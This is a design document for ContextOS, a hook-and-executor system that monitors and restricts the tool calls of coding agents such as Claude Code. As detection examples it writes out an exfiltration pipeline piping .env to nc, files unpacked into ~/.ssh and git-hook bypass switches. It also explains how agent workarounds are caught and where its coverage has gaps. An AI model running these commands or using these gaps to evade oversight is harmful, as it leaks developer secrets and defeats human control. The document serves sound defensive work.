# ContextOS for coding agents

Status: built (`crates/contextos-endpoint`, `ctx endpoint`, `examples/coding-agent`,
Tower `/api/endpoints`, `ctx scan-findings`); see [Delivery](#delivery).

## Problem

The ContextOS gateway decides typed capabilities (`deployment.promote`,
`refund.issue`) that an agent calls through it. A coding agent on a developer's laptop
mostly does not call typed capabilities. It proposes `bash -lc "…"`, file edits, Git
operations and MCP calls, and it runs them with the developer's credentials, shell and
network. None of that passes through a gateway unless something on the machine
intercepts it.

The users are:

| User | What they need answered |
|---|---|
| Developer using the agent | Why was this blocked or held, and what do I do now? Can I let the agent finish the task I asked for without approving every command? |
| Platform or security team | Which machines and agents are covered, and how strongly? Did a secret leave, a protected branch get rewritten, a production context get changed? |
| Incident responder | What did the agent do in this session, on whose authority, and with what result? |

Scale: one decision per tool call, tens to hundreds per session, under the agent's own
latency budget (the hook runs on every call, so it must answer in tens of
milliseconds without a network round trip on the common path).

## Two routes, two guarantees

| Route | How it works | What it guarantees |
|---|---|---|
| **Hook** | The agent calls `ctx endpoint hook claude-code` before and after every tool call; ContextOS answers `deny`, `ask` (with the reason), or nothing. | ContextOS sees and decides every call the agent routes through its hooks. Protection depends on the hooks being configured, not removed, and answering in time: Claude Code runs a tool when a hook crashes or times out. `ctx endpoint status` reports which of these hold. |
| **Controlled execution** | The hook rewrites the call to `ctx endpoint exec --ticket <id>`; ContextOS runs the decided command itself. | The command that runs is the one decided: the ticket is single use and bound to the command, directory and the resolved resources, which are re-resolved before running. Credentials are injected only for matching operations; the environment is scrubbed; an optional sandbox confines writes to the permitted roots and denies the network to commands not decided to use it. |

A check followed by a separate execution is not governed dispatch: between the two,
a symlink can be swapped, a kubeconfig switched or a remote re-pointed. Hook mode is
therefore described as deciding what the agent proposes; only the executor route
claims control over what runs, and it re-resolves before running to close that gap.

Neither route confines the agent process itself, which runs as the developer. An
agent that runs commands outside its tool interface is not seen. Deployments that
need that run the agent in a container whose only route to credentials and the
network is the executor.

## Architecture

```mermaid
flowchart TD
    A["Coding agent"] --> B["Hook: ctx endpoint hook claude-code"]
    B --> C["Observe: shell, path, Git, network, cloud analyzers; secret detectors"]
    C --> D["Decide: policy, task authorization, approvals, holds, session labels"]
    D --> E["Contextual evaluator (optional, may only tighten)"]
    E --> F{"Verdict"}
    F -->|allow| A
    F -->|ask / deny| H["Developer prompt or refusal"]
    F -->|routed| G["Executor: ticket, re-resolve, scrubbed env, sandbox"]
    G --> I["Outcome, redaction, hold if unknown"]
    I --> J["Session journal (hash chained)"]
    A -->|PostToolUse| K["Labels, redaction, outcome"] --> J
```

All state is local (`~/.contextos/endpoint`, or `CONTEXTOS_ENDPOINT_HOME`): the policy
or signed bundle, session state and journals, task authorizations, approvals, holds,
MCP pins and executor tickets. The common path reads only local files.

## The action model

`contextos_endpoint::observation::ActionObservation` is what a proposed call means:

| Field | Holds |
|---|---|
| `identity` | session, tool call id, agent and version |
| `context` | working directory (canonical) and its repository |
| `tool`, `tool_kind`, `input` | the call exactly as proposed |
| `operations` | security-relevant operations with targets: `read_sensitive`, `write_outside_roots`, `write_protected`, `delete_recursive`, `git_force_push`, `network_upload`, `cloud_mutate`, `execute_downloaded`, `dynamic_code`, … |
| `resources` | resolved identities: canonical paths, Git remotes and branches, hosts, AWS profiles, Kubernetes contexts, Terraform workspaces, GCP projects, MCP servers, each with its environment |
| `flows` | data movement from a source (a sensitive file, `env`, a detected secret) to a sink (a host, a commit, an MCP server, the transcript) |
| `unresolved` | what the analysis could not establish, in words |
| `secrets` | detector names that matched the input (never values) |
| `provenance` | analyzer version, policy digest, evaluator name |
| `action_digest` | SHA-256 of the canonical `{tool, input, cwd}`: what an approval binds |

Every operation, resource and flow carries an evidence grade: `observed` (read from the
machine, such as the kubeconfig the command will use), `declared` (written in the
action, such as `--context`), `inferred` (a heuristic, such as a URL in inline Python)
or `unresolved` (a variable, a substitution, a script body). The decision treats
`inferred` facts as hints that may restrict to `ask`, never as identities that permit:
an environment guessed from a name containing `prod` does not satisfy a task
authorization; only a policy mapping of an observed or declared identity does.

### Analyzers

- **Shell** (`shell/`): a reader for POSIX command lines that never expands anything.
  It splits pipelines, sequences, redirections, here-documents, command and process
  substitutions; it flattens compound commands; it unwraps `sudo`, `env`, `timeout`,
  `xargs`, `nohup` and `sh -c` scripts and analyses them like the outer line. A word
  that depends on a variable or substitution is marked dynamic; a program known only
  at run time is `dynamic_code`.
- **Files**: deletion (with reach: a recursive delete containing the repository or
  home is denied, as is one of a credential store or of a directory that holds agent
  settings or the endpoint's state), writes outside the permitted roots, writes to the boundary itself
  (agent hook settings, the endpoint's state, shell start-up files, `.git/hooks`,
  `.git/config`), a credential store's file replaced, or a store or a directory that
  holds one filled with names the command does not give (`tar -x -C ~/.ssh`,
  `cp -r d/. ~/.ssh`), which ask inside the roots too,
  permission changes, and reads of a sensitive-file catalog
  (`.env*`, keys, cloud and cluster credentials, Terraform state) through symlinks.
- **Git**: the remote and branch a push reaches, read from the repository's
  configuration and `HEAD`; force pushes (`--force`, `+refspec`, `--mirror`), remote
  deletions, hooks skipped (`--no-verify`, `core.hooksPath`), work discarded, and
  sensitive files staged for commit.
- **Network**: hosts and payloads for `curl`, `wget`, HTTPie, `nc`/`socat`, `scp`,
  `rsync` and `ssh`, including payload files (`-d @file`, `-F f=@file`, `-T file`) and
  standard input fed by an earlier command of the pipeline.
- **Cloud and release**: `kubectl`/`helm` contexts (from `--context`, else the
  kubeconfig's `current-context`), Terraform workspaces (`TF_WORKSPACE`, else
  `.terraform/environment`), AWS profiles, GCP projects, and which verbs change or
  destroy; package, image and release publishing.
- **Interpreters**: `python -c`, `node -e` and similar are scanned heuristically for
  sensitive paths, URLs, network and deletion calls, graded `inferred`; script files
  are `opaque_script`: their bodies are not analysed, which is what the executor's
  sandbox is for.

Sensitive data read by one command taints what later commands of the same pipeline
send, and what the command consuming a substitution sends: `cat .env | base64 | nc
host 80` is a flow from `.env` to `host`. A file a command copies it to (`cp .env x`,
`cat .env > x`) is sensitive from then on, for the rest of the line and in later calls of
the session, whether or not it exists yet. Removing or overwriting it does not clear it:
a command is judged before it runs, and one in the background may write the file again.
So is an archive or a compressed or encrypted
file made of it (`tar`, `zip`, `7z`, `cpio`, `gzip`, `gpg`, `openssl enc`). A copy made by
a script, or by a program the analysis does not know, is not seen.

## Secrets

Three layers:

1. **Discovery**: built-in high-confidence detectors (cloud keys, Git host tokens,
   payment keys, private key blocks, JWTs, credentials in URLs), the organization's
   patterns (`[[secrets.patterns]]`) and the values of named environment variables
   (`[secrets] named_env`), matched in memory and never recorded.
2. **Propagation**: per call, through pipelines and substitutions; per session, a
   `secrets` label once the session has read sensitive data, which makes later egress
   to hosts not cleared for it `ask` (`tainted_egress`). Labels only rise.
3. **Sinks**: sensitive data to a network host not in `secret_hosts` is `deny`;
   credentials from the environment in headers to an unknown host are `ask`; a
   credential file may authenticate to an allowed host, in a header that names a
   credential (`Authorization`, `Cookie`, `X-Api-Key`), so allow only hosts trusted
   with one, not a wildcard others can serve from; sensitive files staged for
   commit or secrets written into files are `ask`; a sensitive read reaching the
   transcript is redacted from the tool's result (`updatedToolOutput`) where the
   integration supports it, and denied where it does not.

Redaction of an input changes the action. When a call to an MCP tool or a fetch
carries a secret in its arguments, ContextOS redacts it, observes and decides the
rewritten call again, records both digests, and returns the rewritten input with
`ask`, so a person sees what will run. An approval of the original digest does not
cover the rewritten call.

## Authority, approvals and the evaluator

Evidence is separated by where it came from:

| Evidence | Can it expand authority? |
|---|---|
| Task authorization (`ctx endpoint authorize`) | Yes: the only input that does |
| The user's prompts | No: they state intent and are given to the evaluator |
| Repository files | No |
| Tool output, web content, MCP results | No; they also raise the `untrusted` label |
| The agent's own words | No |
| The evaluator's assessment | No: it can only make a decision stricter |

A **task authorization** names the repository, environments and consequential
operations a task may perform, and expires. A cloud change that resolves (by an
observed or declared identity mapped in the policy) to an environment outside the
authorization is denied, whatever any document the agent read says. Inside it, the
change is allowed even after the session read untrusted content.

An **approval** binds one exact action digest, expires, and is used up by the action
it approves. Different arguments, a different directory or a redacted rewrite are a
different digest. It satisfies only the **obligations** it was granted against: a
decision's `ask` reasons are typed obligations (action approval, additional authority,
policy exception, resource access, data egress, security review, outcome
reconciliation, exclusive operation, break-glass, evidence verification), the
endpoint records the ones put to a person, and `ctx endpoint approve` binds the
approval to them and to the asking session. Outcome reconciliation, exclusivity,
break-glass and evidence verification are never satisfied by an approval. An approval
used for a routed command becomes the ticket's **execution grant**
(`contextos.endpoint.execution_grant.v1`): the approval itself with its signature,
bound to the session, action, resolution digest, policy digest, task authorization
and covered obligations, expiring with the approval. Dispatch verifies it again,
redeems it once, and refuses it when anything it binds changed or an obligation it
does not cover appeared. The endpoint's administrative commands (`authorize`, `approve`,
`reconcile`, `policy`, `mcp`) are denied to the agent, as are writes to the endpoint's
state directory and hook settings.

**Which agents** (`[agents]`): an organization that approved some coding agents lists
them, `allowed = [...]` (only these) or `blocked = [...]` (all but these). Every call
from an agent the policy does not allow is denied as `agent_not_allowed`, reads
included. `[agents.platforms.<os>]` (`macos`, `linux`, `windows`) gives a platform
its own `allowed` or `blocked` list in place of the general one, for an agent
approved on some operating systems only. It governs the agents whose hooks ask; an agent with no hook installed is
not stopped by it, which the coverage report and the AI inventory show.

The **contextual evaluator** (`[evaluator]`) is a security model the organization
runs, reached by a command or an HTTPS endpoint. It receives the observation, the
deterministic decision, the task authorization and the session's evidence with its
provenance, and answers `{"suspicion": 0..1, "reason_codes": […]}`, the same answer
as the gateway's trusted action monitor. `suspicion >= deny_at` denies, `>= ask_at`
asks, and an unreachable evaluator gets `on_unavailable`. It is consulted only when
the deterministic decision did not deny, and only for consequential, egress or flow
actions unless `applies_to = "all"`. With `read_code = true` it is also asked about every
action that runs code, and the request's `code` lists the script and build files the
action starts, and the code files these name, as `{"path", "sha256", "text"}` or
`{"path", "withheld"}` with the reason ([limits](../JUDGE.md#scripts-and-build-files)).
Credential files and files the agent's user could not read are withheld, known secrets
are redacted, and a file that changed during the evaluation asks (`code_changed`). It never allows what the deterministic decision
asks about or denies.

**Guidelines in plain English.** `guidelines` lists up to 32 rules of up to 500
characters each, written as a person would say them ("Never change CI workflows
without a linked ticket"). The request carries them numbered, as `guidelines: [{"id":
1, "text": …}]`, and asks the evaluator to cite each one an action breaks as the
reason code `guideline:<id>`. The decision names the rule in words (`guideline:1
"Never change CI workflows without a linked ticket"`). Guidelines come from the
signed policy, so they are the organization's; the action, the repository and tool
output stay data. They add judgment for rules no pattern can express, with the
evaluator's limits: a model can miss a broken rule, so a rule that must always hold
belongs in the deterministic policy. `examples/coding-agent/guidelines_evaluator.py`
is a reference evaluator that judges guidelines with Claude.

## Recovery

**Resource limits** (`[executor.limits]`) bound what a command the executor runs may
use: `max_cpu_seconds` (the kernel's CPU-time limit for each process), `cpu_priority`
(a nice value, for a smaller share of a busy CPU), and `max_processes` and
`max_memory_mb`, which cover the command and everything it starts, found by parent
process so a new session is still counted. The executor measures those two every
quarter second and kills the whole tree when one is exceeded. `[[executor.limits.tools]]`
gives a program (`cargo`, `npm`, named as the command's first word) its own limits.
A burst shorter than the measuring interval can pass; the timeout still bounds the
run. Limits apply to commands the executor runs, so route shell commands through it
(`route = "shell"`) for them to apply to every command.

Recovery semantics are per operation, not per shell command. Operations marked
consequential (Git pushes, uploads, remote shells, cloud changes, publishing) are
claimed in an endpoint-wide **operation ledger** before they can take effect: by the
hook when it allows the call, and by the executor before dispatch (with its process
as the lease and a deadline). A claim is settled when the outcome is reported. One
that reported `interrupted`, failed (an exit code does not prove nothing changed),
was killed by the executor's timeout or its resource limits, or passed its deadline with no outcome becomes
a **hold**; the hold is written before the claim is removed, so a storage failure
leaves the claim to be held later rather than dropping it. Any session's next
decision, `ctx endpoint status`, `holds` and `recover` sweep the ledger, so an
abandoned claim is found without its session returning. Exclusive targets (pushes,
cloud changes, releases; not uploads or remote shells) admit one claim at a time,
atomically under the ledger's lock: the same change from another session gets
`operation_in_progress`. A later call with the same target gets
`prior_outcome_unknown` until a person runs `ctx endpoint
reconcile <hold> --outcome applied|not-applied --evidence "…"`, signed by a listed
approver once approvers are listed; no approval of the repeat clears it, and the hook
denies rather than asks (the agent's permission prompt is not that authority). An
`ask` is claimed too, marked as asked: accepted, it is settled or held like any
other; declined, it reports nothing (Claude Code has no hook event for a declined
prompt), is superseded by the same session's next proposal of it and, at its
deadline, dropped under the `individual` profile or held under `managed` and
`high_assurance`. Claims name resources by canonical identity (a repository's
normalized URL and branch, a cluster's API server, an AWS account, region and
service), so aliases share a claim. Each claim is an attempt of its tool call with
its own id and generation: the same event delivered again gets the existing claim, a
second ticket or a late replay is refused, and only an attempt's own outcome ends it
([ADR-0008](../adr/0008-operation-attempts-and-resource-identity.md)). A command run in the background keeps its
claim until the deadline and is then held, since its outcome is never reported. Read
failures of the ledger or of a hold refuse the decision. An arbitrary shell
command does not get an at-most-once guarantee: it may cause several effects with no
reference to recover them by. Prefer typed operations (the gateway's adapters) for
consequential work, and route opaque shell through the executor.

## Policy distribution and offline behaviour

The policy is a TOML document with safe defaults for every section
([example](../../examples/coding-agent/policy.toml)). An organization distributes it
as a bundle signed with Ed25519 (`ctx endpoint policy sign`), which endpoints accept
only under a key in their trust file. A bundle carries `valid_until`: past it, every
consequential or egress action also gets the bundle's `offline_verdict`, since
revocations may be missing. `suspended` is the fleet kill switch: every action but a
read is denied. A policy that cannot be parsed or verified fails closed: every action
but a read is denied, and the session start tells the agent why.

Tower distributes bundles to enrolled devices. A device enrolls with a single-use (or
counted) token an operator issued and a key it generates. A token is a rollout
profile: who it is for, how many devices it may enroll and has enrolled, the agents
its installer hooks, and optionally a release each device it enrolls gets ahead of the
fleet's policy. Tower answers the installer, which carries the token, only at issue,
and an operator can revoke a token so it enrolls no one else; its reports, signed by that
key and numbered, carry its coverage, the bundle it applied, its mode and open holds.
Tower assigns only bundles signed under its configured `policy_keys` and never signs
one itself; the device installs a bundle Tower hands out only if it verifies under the
device's own trust file. Tower lists which devices acknowledged the assigned bundle,
which are unprotected or partial, which stopped reporting, and journals every
enrollment, assignment, revocation and change of a device's coverage or applied bundle.

The policy moves through Tower in steps a person takes. A **draft** is TOML that Tower
checks the endpoint would parse and keeps by version, with who saved it and why, so a
change is reviewed as a diff before anyone signs it. Someone holding a policy key
signs it (`ctx endpoint policy sign`) and uploads the bundle: a **release**, linked to
the draft version with the same policy digest. **Publishing** a release, with a note,
makes it the fleet's policy, or assigns it to listed devices (a canary group, say),
which then get it instead of the fleet's until an operator returns them to the fleet
policy. Each release lists its publications and how many of the devices assigned it
have applied it ("3 of 4 applied"). `PUT /api/endpoints/policy` uploads and publishes
to the fleet in one step.

Each report also lists the MCP servers the device's agents are configured with:
Claude Code's (the user's and each project's), Cursor's and Codex's, by name, scope,
transport, the program or host it uses, a package name when a launcher such as `npx`
names one, the configuration fingerprint and its pin status. Arguments, environment
and header values and project paths stay on the device. Tower groups them into the
fleet's AI inventory, where a server configured differently on two machines, or
drifted from its pin, stands out. The same inventory lists Claude Code's installed
plugins (name, marketplace, version, whether enabled) and the skills the agents can
load: Claude Code's own and those its plugins ship, and Codex's. Only names are sent,
never a path or a skill's text.

`mode = "shadow"` records every decision in the session journal without enforcing it:
the first rollout step, to measure false blocks before enforcing.

### Policy suggestions

Tower reads the fleet's notable activity and proposes changes with their evidence:
enforce a shadow-mode policy (and what that would have interrupted per device and
day), ask instead of refuse for a rule behind most of it, relax a rule that keeps
sending calls to a person if those approvals are routine, and tell agents, in the
repository's agent instructions, what keeps being refused. Nothing is applied: a
person merges, signs and assigns the policy.

### Risk findings

Tower turns refused, flagged and workaround activity into findings, one per device,
session and category, so a reviewer reads one story instead of a stream. A finding
carries its severity (higher when shadow mode let the call run), the evidence in
order, the endpoint policy change that would address it, and who acknowledged,
resolved or dismissed it and why. New activity reopens a resolved finding. With
Tower's intelligence on, Claude can draft an analysis of a finding; the draft
changes nothing. `[[endpoints.alerts]]` webhooks are told, signed, when a finding at
or above their severity opens, escalates or reopens, so a team hears of it in Slack
(directly, with `format = "slack"`, as each arrives or as a digest every
`digest_minutes`) or PagerDuty (through `examples/notify/relay.py`) without watching
the console.

### Workarounds after a refusal

A refused agent often tries again another way. A session remembers what it refused
for fifteen minutes, and a later call that skips git hooks, runs code built at run
time, touches the refused call's target, or does a distinctive refused operation (a
force push, a recursive delete, a secret read) through another tool or in other words
is journaled as a `workaround` with those signals. Ordinary operations are not
compared: pushing its own branch after a refused force push to `main` is what the
agent should do. The event is evidence for a reviewer; the call is still decided on
its own merits. Setting a hook manager's switch (`HUSKY=0`, `HUSKY_SKIP_HOOKS=1`,
`SKIP_SIMPLE_GIT_HOOKS=1`, `LEFTHOOK=0`) counts as skipping hooks, like
`--no-verify`.

### What ContextOS costs a machine

Each report says what ContextOS itself used since the one before: hook calls and
their 95th-percentile wall time, the CPU used by hooks and the endpoint service
together (as millicores, 1000 being one core averaged over the window) and the most
memory either held. Each hook appends its wall time to `usage/hooks.log` in the state
directory, with its CPU time and peak memory read from `/proc/self` on Linux; on
macOS no such figure is available without unsafe system calls, so a hook's wall time
stands in for its CPU time (reported as an upper bound, `cpu_estimated`). The
service (`ctx endpoint serve`) is sampled with `ps`. Tower keeps a daily rollup per
device and shows the fleet's average over time under **Coding agents → Resource
use** (`GET /api/endpoints/resources`).
### Pausing protection

An organization can let developers pause enforcement for a while, for an emergency
or to unblock work the policy gets wrong, by publishing a policy with

```toml
[pause]
allowed = true
max_minutes = 60
```

`ctx endpoint pause --minutes 30 --reason "…"` (through the endpoint service when it
runs; a service's `agent` users may call it) records the pause in the state
directory, and `ctx endpoint resume` ends it. While a pause is in force the endpoint
runs the policy in shadow mode: every decision is still made and journaled, nothing
is enforced. A pause has no effect when the policy does not allow it, when it would
outlast `max_minutes`, while Tower has suspended coding agents on the device, or when
the policy is invalid. Each report carries the pause, so Tower journals
`protection_paused` (with who, until when and why) and `protection_resumed`, and the
device is listed as "protection paused". The setting is part of the signed policy, so
it is changed by publishing a policy from Tower, like any other.

### Drift, repair and health events

Tower compares each device's report with the one before and journals what changed:
a policy bundle applied, an agent's hooks gone (`drift_detected`) or back
(`protection_restored`), and health checks or profile guarantees that started or
stopped failing. With

```toml
[fleet]
repair_hooks = true
```

the endpoint reinstalls user-scope hooks that disappeared since its last report,
before reporting, and the report names each repair; Tower records the drift and
`repair_succeeded` or `repair_failed`. Repair narrows the window to the report
interval, it does not close it: managed hooks are what a user cannot remove.

### Activity across the fleet

After each report an enrolled device sends Tower what its session journals recorded
since the last batch Tower acknowledged: sessions, prompts, tool calls with their
verdict, outcomes and holds. Batches are signed with the device key and numbered
separately from reports; each event names its session and journal sequence and hash,
so Tower skips what it has already seen and can cite the device's own evidence. The
policy decides what leaves the device:

```toml
[telemetry]
# "metadata" (default): tool names, verdicts, reason codes and operation kinds.
# "redacted": also short previews of commands, paths and prompts, as the journal
#             kept them (secrets already redacted; nothing when [privacy] capture
#             is "metadata"). "off": nothing.
activity = "metadata"
```

A tool call's status is `blocked` (denied and enforced), `asked` (sent to a person),
`flagged` (a verdict shadow mode did not enforce, or the evaluator's suspicion at 50%
or more) or `allowed`. Tower keeps the events in three signed journals (the fleet's,
the device's, and one for everything not plainly allowed) and a rollup per day, so
the console's counts never come from scanning events and its filtered views read the
narrowest journal. Delivery is at least once: a crash after Tower appended a batch
but before it recorded the sessions' marks can repeat events, never lose them.

## Coverage

`ctx endpoint status` reports, per agent integration, its protection posture
(`contextos.endpoint.posture.v1`): each prerequisite as a check that `passed`,
`failed`, was `unverified` or is `not_applicable`, and the status they add up to.
Installation is not enforcement, and an unverified prerequisite never counts as
passed:

- `confined_execution_verified`: `protected`, with every shell command routed through
  the executor under a confinement tried on this machine;
- `protected`: hooks for every event and tool in managed settings with
  `allowManagedHooksOnly`, `"onFailure": "block"` on every ContextOS `PreToolUse`
  handler, outcome events hooked, a supported agent version, a valid policy in
  enforce mode, a writable state directory and a passing enforcement probe
  (`ctx endpoint verify`) from the last 7 days;
- `partially_protected`: enforcing, with one of those failed or unverified;
- `observation_only`: hooked, policy in shadow mode;
- `degraded`: hooks disabled, policy invalid, expired or suspended, the state
  directory unwritable, the probe failed, or a configured confinement broken;
- `not_installed`: no pre-tool hook;
- `unsupported`: another coding agent found on `PATH` with no ContextOS integration.
  Discovery is a `PATH` scan and is labelled as such.

## Measuring it

Route coverage, harmful actions prevented, false blocks, task completion and latency
are measured separately: a detection rate cannot compensate for an unprotected route.
`examples/coding-agent` runs ten scenarios through the real binary, each harmful case
with its benign counterpart, and prints the latency distribution of the hook calls
(about 25 ms at the median on a laptop, process start included):

1. secret upload; 2. credential printing; 3. destructive deletion; 4. protected-branch
push; 5. unauthorized cloud target; 6. malicious repository instruction; 7. MCP
configuration drift; 8. approval mismatch; 9. subprocess escape (a nested shell, a
downloaded script, and on macOS an opaque script confined by the executor's sandbox);
10. timeout recovery.

## Limits

- The shell reader does not execute. It expands what needs no run-time value (brace
  expansion, line continuations, `$'…'` escapes, `~` and `~+`), the variables that
  name the user's directories (`$HOME`, `$USER`, `$TMPDIR`, `$XDG_CONFIG_HOME`,
  `$PWD`, `$(pwd)`), and variables the same line assigns a known value
  (`d=~/.config; … $d/x`); every other variable, `~user` and `~-` leave their word
  `unresolved`, as does a `..` after a directory that does not exist yet (the line may
  create it as a symlink). It reads the substitutions nested in arithmetic and
  parameter expansions and in unquoted here-documents, the scripts a shell reads from
  a here-document or here-string, and follows `cd`, `cd -`, `pushd` and `popd`; a
  directory change it cannot follow leaves relative paths judged as outside the
  roots. An `alias` definition is read as the command it runs; aliases, functions and
  `PATH` shadowing already defined in the agent's shell are not seen. A program named
  by a variable is `dynamic_code`, and so is one `xargs` puts together from its input
  (`xargs -I{} sh -c '{}'`): it asks, whatever the input turns out to be.
- A write or deletion whose target is only known at run time asks
  (`write_unresolved`, `delete_unresolved`), and so does running a script the same
  line writes.
- Script bodies, Makefiles and package scripts are opaque: the analysis reads a small
  script file only for references to `ctx endpoint`'s administrative subcommands and
  its state directory. An evaluator with `read_code = true` is given their text and can
  make the decision stricter. The executor's sandbox (or a container `wrapper`) with
  `route = "shell"` bounds what opaque code can write and reach; the hook alone does
  not, and `ctx endpoint status` reports which (`policy.opaque_code`). Under the
  `high_assurance` profile opaque code that the executor does not confine is denied
  (`opaque_script`; `[rules] opaque_script` overrides, for any profile).
- Programs that start commands from their arguments, program files, environment or
  configuration are read for the command they start: wrappers (`nohup`, `timeout`,
  `watch`, `strace` …, including a whole command given as one word), `awk`/`sed -f`
  and `make -f` on standard input, `at`, `batch`, `parallel`, `gdb`, `xargs -I`,
  variables such as `GIT_PAGER`, `EDITOR`, `GIT_SSH_COMMAND` and `LESSOPEN`, `git -c`
  settings that name commands, Git's `--upload-pack`/`--receive-pack`, and database
  clients' shell escapes (`psql \!`, `mysql system`, `sqlite3 .shell`). A program not
  in these lists that runs its arguments as a command is not seen.
- **Confinement on Linux needs bubblewrap.** It is the default where it works
  (`confinement = "auto"`); `confinement = "linux-bubblewrap"` requires it. Either runs
  each command under `bwrap` (from `/usr/bin` or `/usr/local/bin`, never `PATH`) with
  the filesystem read-only except the permitted roots, the home directory's credential
  stores covered (an empty directory or `/dev/null`) unless named in `[executor]
  readable`, and no network unless the command was decided to use it. Bubblewrap needs unprivileged user namespaces; where
  the kernel or a security module refuses them, or `bwrap` is missing, confined
  commands fail rather than run unconfined. Without it, opaque code runs with the
  user's rights unless a container `wrapper` is configured.
- The state directory (approvals, authorizations, trust, the installed bundle) is
  protected from the routes the analysis sees: `ctx endpoint` under any program name,
  inline code and scripts that name it. Unconfined code running as the same user can
  still write it directly. Approver keys close that for grants: once `trust.json` lists
  approvers, an approval or task authorization counts only when signed by one, with a
  key encrypted under a passphrase the agent does not know (Argon2id,
  XChaCha20-Poly1305). That holds as long as `trust.json` itself is out of reach:
  provision it, and the policy bundle, read-only through MDM. Holds are files too;
  unconfined code can remove one, which loses the reminder but grants nothing.
- Inline interpreter code (`python -c`, `node -e`, `perl -e`, `ruby -e`, `php -r`,
  and the same fed on standard input) is read by pattern, not executed: literal paths
  given to delete, write, copy and `open(…, "w")` calls are judged as the shell's
  would be, and a literal command given to `os.system`, `subprocess`,
  `child_process` and their kin is read as a shell line. In Python, `open(p, "w")` is
  judged by every path `p` can be when the code binds `p` only to literals: by
  assignment, in a loop over a list of them, or as the parameter of a function whose
  every call passes one. The same calls on any other value ask (`dynamic_code`,
  `write_unresolved`, `delete_unresolved`), as does a relative path in code that
  changes its working directory.
  Code that reaches the file system another way (a library, `getattr`, encoded text)
  is not seen: on Linux nothing confines it (see above).
- Reads of credential files are allowed and their output redacted by default
  (`sensitive_reads = "redact"`); egress of what was read is denied. Set `"deny"` or
  `"ask"` to stop the reads.
- `Grep`, `Glob` and `LS` are judged by the paths and file patterns they search;
  tools ContextOS does not know (`Task`, `TodoWrite`, a new tool) are allowed with an
  `unresolved` note, since the calls a subagent makes reach the hook themselves.
- MCP pins cover the server's launch configuration as the agent's settings files
  describe it. A changed tool description behind an unchanged configuration is not
  visible to a hook; route such servers through the gateway's MCP proxy, which pins
  tool definitions.
- The journal is tamper-evident (hash chained), not tamper-proof: the agent runs as
  the same user, which is why writes to the state directory are denied to it.
- One agent integration (Claude Code), checked live against a pinned Claude Code
  version by an opt-in script; the macOS sandbox (opt-in) and bubblewrap on Linux
  (default where it works) for confinement. Other
  agents are reported as `unsupported` rather than counted as covered.

## Delivery

| Step | Deliverable | Status |
|---|---|---|
| 1 | One coding-agent integration, local decisions, shadow mode, coverage report | Built: Claude Code hooks, `ctx endpoint status` |
| 2 | File, Git, shell, network and cloud analyzers; secret detectors | Built, with harmful and benign cases in tests and the example |
| 3 | Controlled executor and scoped credentials | Built: tickets, re-resolution, scrubbed environment, scoped credentials, macOS sandbox, timeout holds |
| 4 | Contextual evaluator through the monitor contract | Built: command and HTTPS transports, restrictive only |
| 5 | Managed endpoint fleet in Tower | Built: signed bundles with offline and suspension rules; enrollment with device keys, signed and numbered reports, bundle assignment and acknowledgement, coverage and health issues in Tower (`/api/endpoints`) |
| 6 | Scanner findings and remediation workflow | Built: `ctx scan-findings` reads SARIF into a ledger kept with the repository, records fixes (commit, change, tests, a reviewer other than the author, and the verified endpoint journal of the agent session that made it), accepted risks and false positives, and gates a release with its evidence ([guide](../GUIDE.md#gate-on-security-scanner-findings)) |
| 7 | Authority and recovery at dispatch (review of alpha.26) | Built: typed obligations, execution grants verified and redeemed at dispatch, the endpoint-wide operation ledger with cross-session recovery, signed reconciliation, posture with explicit prerequisites and `ctx endpoint verify` ([ADR 0007](../adr/0007-endpoint-authority-at-dispatch.md)) |
